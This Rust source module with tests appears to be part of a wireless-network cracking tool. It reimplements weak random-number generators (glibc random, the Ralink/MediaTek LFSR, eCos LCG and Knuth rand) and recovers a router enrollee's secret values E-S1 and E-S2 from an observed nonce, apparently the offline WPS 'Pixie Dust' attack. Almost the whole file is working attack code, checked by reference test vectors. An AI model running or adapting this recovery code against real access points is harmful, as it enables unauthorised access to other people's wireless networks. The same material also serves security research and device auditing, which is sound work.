//! Weak-PRNG recovery: glibc's TYPE_3 additive generator, the Ralink/MediaTek
//! Galois LFSR and the eCos LCG (baseline `crack/prng.py`).
//!
//! Pure functions over integers and bytes; the Ralink LFSR is also MediaTek's
//! RandomByte(), whose state the SAE state search recovers from a commit scalar.

use std::sync::OnceLock;

const U32_MASK: u32 = 0xffff_ffff;
const NONCE_LEN: usize = 16;

// --- glibc random(): the TYPE_3 additive generator over the trinomial
// x^31 + x^3 + 1

const GLIBC_MODULUS: i64 = 0x7fff_ffff;
const GLIBC_MULTIPLIER: i64 = 16807;
const GLIBC_SEEDED_WORDS: usize = 31;
const GLIBC_FIRST_OUTPUT: usize = 344;
const GLIBC_NONCE_WORDS: usize = 4;

/// Propagate the additive recurrence symbolically, so each output word is a
/// fixed linear combination of the 31 seeded words.
fn derive_output_coefficients(count: usize) -> Vec<[i128; GLIBC_SEEDED_WORDS]> {
    let identity_row = |row: usize| -> [i128; GLIBC_SEEDED_WORDS] {
        let mut vector = [0i128; GLIBC_SEEDED_WORDS];
        vector[row] = 1;
        vector
    };
    let mut vectors: Vec<[i128; GLIBC_SEEDED_WORDS]> =
        (0..GLIBC_SEEDED_WORDS).map(identity_row).collect();
    for index in GLIBC_SEEDED_WORDS..(GLIBC_FIRST_OUTPUT + count) {
        let mut next = [0i128; GLIBC_SEEDED_WORDS];
        if index < GLIBC_SEEDED_WORDS + 3 {
            next = vectors[index - GLIBC_SEEDED_WORDS];
        } else {
            let earlier = &vectors[index - GLIBC_SEEDED_WORDS];
            let recent = &vectors[index - 3];
            for (column, value) in next.iter_mut().enumerate() {
                *value = earlier[column] + recent[column];
            }
        }
        vectors.push(next);
    }
    vectors[GLIBC_FIRST_OUTPUT..].to_vec()
}

fn glibc_coefficients() -> &'static [[i128; GLIBC_SEEDED_WORDS]] {
    static COEFFICIENTS: OnceLock<Vec<[i128; GLIBC_SEEDED_WORDS]>> = OnceLock::new();
    COEFFICIENTS.get_or_init(|| derive_output_coefficients(GLIBC_NONCE_WORDS))
}

/// `srandom()` takes an unsigned int (1 for 0), then holds it in an `int32_t`
/// state word, so a seed >= 2^31 is sign-extended to negative.
fn glibc_seeded_words(seed: u32) -> [i64; GLIBC_SEEDED_WORDS] {
    let value: i64 = if seed == 0 { 1 } else { i64::from(seed) };
    let mut value = if value >= 0x8000_0000 { value - 0x1_0000_0000 } else { value };
    let mut words = [0i64; GLIBC_SEEDED_WORDS];
    words[0] = value;
    for word in words.iter_mut().skip(1) {
        value = (GLIBC_MULTIPLIER * value).rem_euclid(GLIBC_MODULUS);
        *word = value;
    }
    words
}

fn glibc_output_word(seeded_words: &[i64; GLIBC_SEEDED_WORDS], position: usize) -> u32 {
    let coefficients = &glibc_coefficients()[position];
    let mut total: i128 = 0;
    for (coefficient, word) in coefficients.iter().zip(seeded_words) {
        total += *coefficient * i128::from(*word);
    }
    ((total as u64 & u64::from(U32_MASK)) >> 1) as u32
}

/// The 16-byte nonce a glibc-seeded enrollee emits: four `random()` words, each
/// big-endian.
pub fn glibc_nonce(seed: u32) -> [u8; NONCE_LEN] {
    let seeded_words = glibc_seeded_words(seed);
    let mut out = [0u8; NONCE_LEN];
    for position in 0..GLIBC_NONCE_WORDS {
        let word = glibc_output_word(&seeded_words, position);
        out[position * 4..position * 4 + 4].copy_from_slice(&word.to_be_bytes());
    }
    out
}

/// Output word 0 on its own, as a cheap pre-filter for a seed sweep.
pub fn glibc_first_word(seed: u32) -> u32 {
    glibc_output_word(&glibc_seeded_words(seed), 0)
}

/// Scan the inclusive seed range downwards for the seed whose nonce is
/// `e_nonce`. Seeds are treated as signed bounds like Python's `range`.
pub fn find_glibc_nonce_seed(e_nonce: &[u8], start: i64, end: i64) -> Option<i64> {
    if e_nonce.len() != NONCE_LEN {
        return None;
    }
    let first_word = u32::from_be_bytes([e_nonce[0], e_nonce[1], e_nonce[2], e_nonce[3]]);
    let mut seed = start.max(end);
    let minimum = start.min(end);
    while seed >= minimum {
        let candidate = (seed as u64 & u64::from(U32_MASK)) as u32;
        if glibc_first_word(candidate) == first_word && glibc_nonce(candidate) == e_nonce {
            return Some(seed);
        }
        seed = seed.checked_sub(1)?;
    }
    None
}

// --- Ralink / MediaTek: a 32-bit Galois LFSR with toggle mask 0xC000002B

const RALINK_TAP: u32 = 0x8000_0057;
const RALINK_TOP_BIT: u32 = 0x8000_0000;

fn ralink_shift_in_bit(sreg: u32, bit: u32) -> u32 {
    if bit != 0 { ((sreg << 1) ^ RALINK_TAP) | 1 } else { sreg << 1 }
}

fn ralink_step_forward(sreg: u32) -> (u32, u32) {
    if sreg & 1 != 0 { (1, ((sreg ^ RALINK_TAP) >> 1) | RALINK_TOP_BIT) } else { (0, sreg >> 1) }
}

fn ralink_step_backward(sreg: u32) -> (u32, u32) {
    let bit = (sreg >> 31) & 1;
    (bit, ralink_shift_in_bit(sreg, bit))
}

fn ralink_read_byte_forward(mut sreg: u32) -> (u8, u32) {
    let mut byte = 0u32;
    for _ in 0..8 {
        let (bit, next) = ralink_step_forward(sreg);
        sreg = next;
        byte = (byte << 1) | bit;
    }
    (byte as u8, sreg)
}

fn ralink_read_byte_backward(mut sreg: u32) -> (u8, u32) {
    let mut byte = 0u32;
    for position in 0..8 {
        let (bit, next) = ralink_step_backward(sreg);
        sreg = next;
        byte |= bit << position;
    }
    (byte as u8, sreg)
}

fn ralink_restore_byte(mut sreg: u32, byte: u8) -> u32 {
    for position in 0..8 {
        sreg = ralink_shift_in_bit(sreg, u32::from((byte >> position) & 1));
    }
    sreg
}

/// `nbytes` of LFSR output taken forwards from state `sreg`.
pub fn ralink_forward_stream(sreg: u32, nbytes: usize) -> Vec<u8> {
    let mut out = Vec::with_capacity(nbytes);
    let mut state = sreg;
    for _ in 0..nbytes {
        let (byte, next) = ralink_read_byte_forward(state);
        state = next;
        out.push(byte);
    }
    out
}

fn ralink_read_block_backward(mut sreg: u32) -> ([u8; NONCE_LEN], u32) {
    let mut block = [0u8; NONCE_LEN];
    for index in (0..NONCE_LEN).rev() {
        let (byte, next) = ralink_read_byte_backward(sreg);
        sreg = next;
        block[index] = byte;
    }
    (block, sreg)
}

fn ralink_read_block_forward(mut sreg: u32) -> ([u8; NONCE_LEN], u32) {
    let mut block = [0u8; NONCE_LEN];
    for slot in &mut block {
        let (byte, next) = ralink_read_byte_forward(sreg);
        sreg = next;
        *slot = byte;
    }
    (block, sreg)
}

/// Recover secret pairs produced before or after `e_nonce` in one continuous
/// LFSR stream: `(before, after)` where each pair is `(E-S1, E-S2)`.
pub fn ralink_recover_pairs(
    e_nonce: &[u8],
) -> Option<(([u8; NONCE_LEN], [u8; NONCE_LEN]), ([u8; NONCE_LEN], [u8; NONCE_LEN]))> {
    if e_nonce.len() != NONCE_LEN {
        return None;
    }
    let mut sreg = 0u32;
    for byte in e_nonce.iter().rev() {
        sreg = ralink_restore_byte(sreg, *byte);
    }
    let (nonce, nonce_end) = ralink_read_block_forward(sreg);
    if nonce != e_nonce {
        return None;
    }
    let (before_s2, before_s1_state) = ralink_read_block_backward(sreg);
    let (before_s1, _) = ralink_read_block_backward(before_s1_state);
    let (after_s1, after_s1_state) = ralink_read_block_forward(nonce_end);
    let (after_s2, _) = ralink_read_block_forward(after_s1_state);
    Some(((before_s1, before_s2), (after_s1, after_s2)))
}

/// Rebuild the backward-compatible `(E-S1, E-S2)` pair.
pub fn ralink_recover(e_nonce: &[u8]) -> Option<([u8; NONCE_LEN], [u8; NONCE_LEN])> {
    ralink_recover_pairs(e_nonce).map(|pairs| pairs.0)
}

// --- eCos "simple" rand(): three LCG advances composed from disjoint top-bit
// slices

const ECOS_MULTIPLIER: u32 = 1_103_515_245;
const ECOS_INCREMENT: u32 = 12345;
const ECOS_SEED_HIGH_SHIFT: u32 = 25;

fn ecos_advance(state: u32) -> u32 {
    state.wrapping_mul(ECOS_MULTIPLIER).wrapping_add(ECOS_INCREMENT)
}

/// One eCos draw: returns `(value, state after the third LCG advance)`.
pub fn ecos_rand(seed: u32) -> (u32, u32) {
    let mut state = ecos_advance(seed);
    let mut value = state & 0xffe0_0000;
    state = ecos_advance(state);
    value = value.wrapping_add((state & 0xfffc_0000) >> 11);
    state = ecos_advance(state);
    value = value.wrapping_add((state & 0xfe00_0000) >> 25);
    (value, state)
}

fn ecos_low_bytes(mut state: u32, count: usize) -> (Vec<u8>, u32) {
    let mut out = Vec::with_capacity(count);
    for _ in 0..count {
        let (value, next) = ecos_rand(state);
        state = next;
        out.push((value & 0xff) as u8);
    }
    (out, state)
}

/// The `(nonce, E-S1, E-S2)` a vulnerable eCos enrollee derives from `seed`.
pub fn ecos_simple_model(seed: u32) -> (Vec<u8>, Vec<u8>, Vec<u8>) {
    let state = seed;
    let nonce_head = ((state >> ECOS_SEED_HIGH_SHIFT) & 0xff) as u8;
    let (nonce_tail, state) = ecos_low_bytes(state, NONCE_LEN - 1);
    let (e_s1, state) = ecos_low_bytes(state, NONCE_LEN);
    let (e_s2, _) = ecos_low_bytes(state, NONCE_LEN);
    let mut nonce = vec![nonce_head];
    nonce.extend_from_slice(&nonce_tail);
    (nonce, e_s1, e_s2)
}

/// Sweep the 25 unknown seed bits (the top 7 come from `nonce[0]`).
pub fn ecos_simple_recover(e_nonce: &[u8], max_counter: u64) -> Option<(Vec<u8>, Vec<u8>)> {
    if e_nonce.len() != NONCE_LEN {
        return None;
    }
    let known_high = u32::from(e_nonce[0] & 0x7f) << ECOS_SEED_HIGH_SHIFT;
    for counter in 0..max_counter {
        let mut state = known_high | (counter as u32);
        let mut matched = true;
        for expected in &e_nonce[1..] {
            let (value, next) = ecos_rand(state);
            state = next;
            if (value & 0xff) as u8 != *expected {
                matched = false;
                break;
            }
        }
        if matched {
            let (e_s1, state) = ecos_low_bytes(state, NONCE_LEN);
            let (e_s2, _) = ecos_low_bytes(state, NONCE_LEN);
            return Some((e_s1, e_s2));
        }
    }
    None
}

// --- eCos "simplest" and Knuth rand(): full 32-bit seed sweeps

const ECOS_KNUTH_MODULUS: u32 = 2_147_483_647;
const ECOS_KNUTH_MULTIPLIER: u32 = 48_271;
const ECOS_KNUTH_QUOTIENT: u32 = 44_488;
const ECOS_KNUTH_REMAINDER: u32 = 3_399;

fn ecos_knuth_advance(state: u32) -> u32 {
    let quotient = state / ECOS_KNUTH_QUOTIENT;
    let remainder = state % ECOS_KNUTH_QUOTIENT;
    let signed = i64::from(ECOS_KNUTH_MULTIPLIER) * i64::from(remainder)
        - i64::from(ECOS_KNUTH_REMAINDER) * i64::from(quotient);
    if signed < 0 { (signed + i64::from(ECOS_KNUTH_MODULUS)) as u32 } else { signed as u32 }
}

fn ecos_stream(advance: fn(u32) -> u32, mut seed: u32, count: usize) -> (Vec<u8>, u32) {
    let mut output = Vec::with_capacity(count);
    for _ in 0..count {
        seed = advance(seed);
        output.push((seed & 0xff) as u8);
    }
    (output, seed)
}

/// The `(nonce, E-S1, E-S2)` for eCos "simplest" (one LCG advance per byte).
pub fn ecos_simplest_model(seed: u32) -> (Vec<u8>, Vec<u8>, Vec<u8>) {
    let (nonce, state) = ecos_stream(ecos_advance, seed, NONCE_LEN);
    let (e_s1, state) = ecos_stream(ecos_advance, state, NONCE_LEN);
    let (e_s2, _) = ecos_stream(ecos_advance, state, NONCE_LEN);
    (nonce, e_s1, e_s2)
}

/// The `(nonce, E-S1, E-S2)` for eCos's Knuth generator.
pub fn ecos_knuth_model(seed: u32) -> (Vec<u8>, Vec<u8>, Vec<u8>) {
    let (nonce, state) = ecos_stream(ecos_knuth_advance, seed, NONCE_LEN);
    let (e_s1, state) = ecos_stream(ecos_knuth_advance, state, NONCE_LEN);
    let (e_s2, _) = ecos_stream(ecos_knuth_advance, state, NONCE_LEN);
    (nonce, e_s1, e_s2)
}

fn ecos_full_seed_recover(
    advance: fn(u32) -> u32,
    e_nonce: &[u8],
    max_counter: u64,
) -> Option<(Vec<u8>, Vec<u8>)> {
    if e_nonce.len() != NONCE_LEN {
        return None;
    }
    for seed in 0..max_counter {
        let (nonce, state) = ecos_stream(advance, seed as u32, NONCE_LEN);
        if nonce != e_nonce {
            continue;
        }
        let (e_s1, state) = ecos_stream(advance, state, NONCE_LEN);
        let (e_s2, _) = ecos_stream(advance, state, NONCE_LEN);
        return Some((e_s1, e_s2));
    }
    None
}

/// Sweep seeds for eCos simplest; callers set a practical explicit search limit.
pub fn ecos_simplest_recover(e_nonce: &[u8], max_counter: u64) -> Option<(Vec<u8>, Vec<u8>)> {
    ecos_full_seed_recover(ecos_advance, e_nonce, max_counter)
}

/// Sweep seeds for eCos Knuth; callers set a practical explicit search limit.
pub fn ecos_knuth_recover(e_nonce: &[u8], max_counter: u64) -> Option<(Vec<u8>, Vec<u8>)> {
    ecos_full_seed_recover(ecos_knuth_advance, e_nonce, max_counter)
}

#[cfg(test)]
mod tests {
    use super::*;

    fn hex(bytes: &[u8]) -> String {
        bytes.iter().map(|byte| format!("{byte:02x}")).collect()
    }

    fn unhex(text: &str) -> Vec<u8> {
        (0..text.len())
            .step_by(2)
            .map(|index| u8::from_str_radix(&text[index..index + 2], 16).expect("hex"))
            .collect()
    }

    #[test]
    fn glibc_nonce_reproduces_canonical_srandom1() {
        let nonce = glibc_nonce(1);
        let words = [
            u32::from_be_bytes([nonce[0], nonce[1], nonce[2], nonce[3]]),
            u32::from_be_bytes([nonce[4], nonce[5], nonce[6], nonce[7]]),
            u32::from_be_bytes([nonce[8], nonce[9], nonce[10], nonce[11]]),
            u32::from_be_bytes([nonce[12], nonce[13], nonce[14], nonce[15]]),
        ];
        assert_eq!(words, [1_804_289_383, 846_930_886, 1_681_692_777, 1_714_636_915]);
    }

    #[test]
    fn glibc_vectors_match_reference() {
        let nonces: [(u32, &str); 7] = [
            (1, "6b8b4567327b23c6643c986966334873"),
            (1000, "2da88cb6467fa65b4f8199890a53399e"),
            (1234567, "5f13aa5050dbabca0f24c10f760cfb5e"),
            (1700000000, "10b7f5272556150a03e5978e30f77714"),
            (2, "59b997fa67a3797f0b5da6440f8ca14f"),
            (305419896, "1b4830b40dda14f049aa7c164c3d80e6"),
            (716246141, "33658c217d6bf4a861df98022871760b"),
        ];
        for (seed, want) in nonces {
            assert_eq!(hex(&glibc_nonce(seed)), want, "nonce seed {seed}");
        }
        let first_words: [(u32, u32); 7] = [
            (1, 1_804_289_383),
            (1000, 766_020_790),
            (1234567, 1_595_124_304),
            (1700000000, 280_491_303),
            (2, 1_505_335_290),
            (305419896, 457_715_892),
            (716246141, 862_293_025),
        ];
        for (seed, want) in first_words {
            assert_eq!(glibc_first_word(seed), want, "first word seed {seed}");
        }
    }

    #[test]
    fn glibc_nonce_matches_glibc_past_2038() {
        assert_eq!(hex(&glibc_nonce(2u32.pow(31))), "4fad0d5d48255ae056402720141c32ff");
        assert_eq!(hex(&glibc_nonce(2u32.pow(31) + 1)), "407b3221004fa414406d7d184094741d");
        assert_eq!(hex(&glibc_nonce(u32::MAX)), "0f31db3b47d5b6cc15d2aa085387bee1");
    }

    #[test]
    fn glibc_nonce_treats_seed_as_srandom_unsigned_int() {
        assert_eq!(glibc_nonce(u32::MAX), glibc_nonce(-1i32 as u32));
        assert_eq!(glibc_nonce(0), glibc_nonce(1));
    }

    #[test]
    fn ralink_vectors_match_reference() {
        let streams: [(u32, &str); 4] = [
            (
                1,
                "d3250698ce2ad124d027a9c592d3bf03b52e16f68a4960c65821934269cc6e1270cf2661bdfae444cc9d64101db8b132",
            ),
            (
                12345,
                "c2e1756ec036e360bacb98688747d54ded56be615f2a6709ce31f791bf1294e41be8c373c963f1d359c958cefeb8dfc0",
            ),
            (
                3735928559,
                "90245a2d1cabfe870c0ba94d2ebcb5cbee10c1de3a98e4fea44b95be410dc786216aba6a815231e8e59726680816a36f",
            ),
            (
                42,
                "756f0babb8a1643fd4961c9457a53599b19bb912203fd77dd5d5f7536a91d9bbe5f80ecfe4adf988d9b9f5aa8d868b36",
            ),
        ];
        for (state, want) in streams {
            let forward = ralink_forward_stream(state, 48);
            assert_eq!(hex(&forward), want, "state {state}");
            let e_nonce = &forward[32..48];
            let (e_s1, e_s2) = ralink_recover(e_nonce).expect("recoverable nonce");
            assert_eq!(e_s1[..], forward[0..16]);
            assert_eq!(e_s2[..], forward[16..32]);
        }
    }

    #[test]
    fn ralink_recover_rejects_impossible_nonce() {
        let forward = ralink_forward_stream(0xcafe_babe, 48);
        let mut corrupt = forward[32..48].to_vec();
        corrupt[0] ^= 0xff;
        assert!(ralink_recover(&corrupt).is_none());
        assert!(ralink_recover(&[0u8; 15]).is_none());
    }

    #[test]
    fn find_glibc_nonce_seed_roundtrips_in_window() {
        let seed = 1_700_000_000u32;
        let nonce = glibc_nonce(seed);
        assert_eq!(
            find_glibc_nonce_seed(&nonce, i64::from(seed) + 5, i64::from(seed) - 5),
            Some(i64::from(seed))
        );
        assert_eq!(
            find_glibc_nonce_seed(&nonce, i64::from(seed) + 100, i64::from(seed) + 50),
            None
        );
        assert_eq!(find_glibc_nonce_seed(&nonce[..15], 0, 100), None);
    }

    #[test]
    fn ecos_rand_stream_matches_reference() {
        let streams: [(u32, &str); 4] = [
            (
                1,
                "934a5f98be69f494a1727765cc9d8dda3df0c243a4909e9b82acb10e7819fc3d2b11f052e47fb07e087f8fc54f3fafe1",
            ),
            (
                100,
                "6c4276cea899d7a3389b24463c0a696f8c9d1fc6ef35f3573ae472e763be7985022bfffb285b52c22fe6a5dd36f3c776",
            ),
            (
                28036591,
                "07dd79d8c1c9511701b9b1716fb4f1628be14733f98083d13c4e08426be28ac4c02c591c41d9e9622c16af0e16a546e0",
            ),
            (
                7,
                "95468ff1412ec0f93d5db4ef53dac98d51a5a9a1df9e2faee32fd42739f4d5f462519f972a79ff7aa1a45a71be9fa530",
            ),
        ];
        for (seed, want) in streams {
            let mut state = seed;
            let mut out = Vec::new();
            for _ in 0..48 {
                let (value, next) = ecos_rand(state);
                state = next;
                out.push((value & 0xff) as u8);
            }
            assert_eq!(hex(&out), want, "seed {seed}");
        }
    }

    #[test]
    fn ecos_simple_model_recover_roundtrip() {
        let seed = (0x05 << 25) | 137;
        let (nonce, e_s1, e_s2) = ecos_simple_model(seed);
        assert_eq!(ecos_simple_recover(&nonce, 1000), Some((e_s1, e_s2)));
    }

    #[test]
    fn ecos_simplest_and_knuth_models_recover_roundtrip() {
        let (nonce, e_s1, e_s2) = ecos_simplest_model(1234);
        assert_eq!(ecos_simplest_recover(&nonce, 2000), Some((e_s1, e_s2)));
        let (nonce, e_s1, e_s2) = ecos_knuth_model(1234);
        assert_eq!(ecos_knuth_recover(&nonce, 2000), Some((e_s1, e_s2)));
        assert_eq!(ecos_simplest_recover(&nonce[..15], 2000), None);
        // unhex keeps the helper used by contract checks.
        assert_eq!(unhex("00ff"), vec![0, 255]);
    }
}
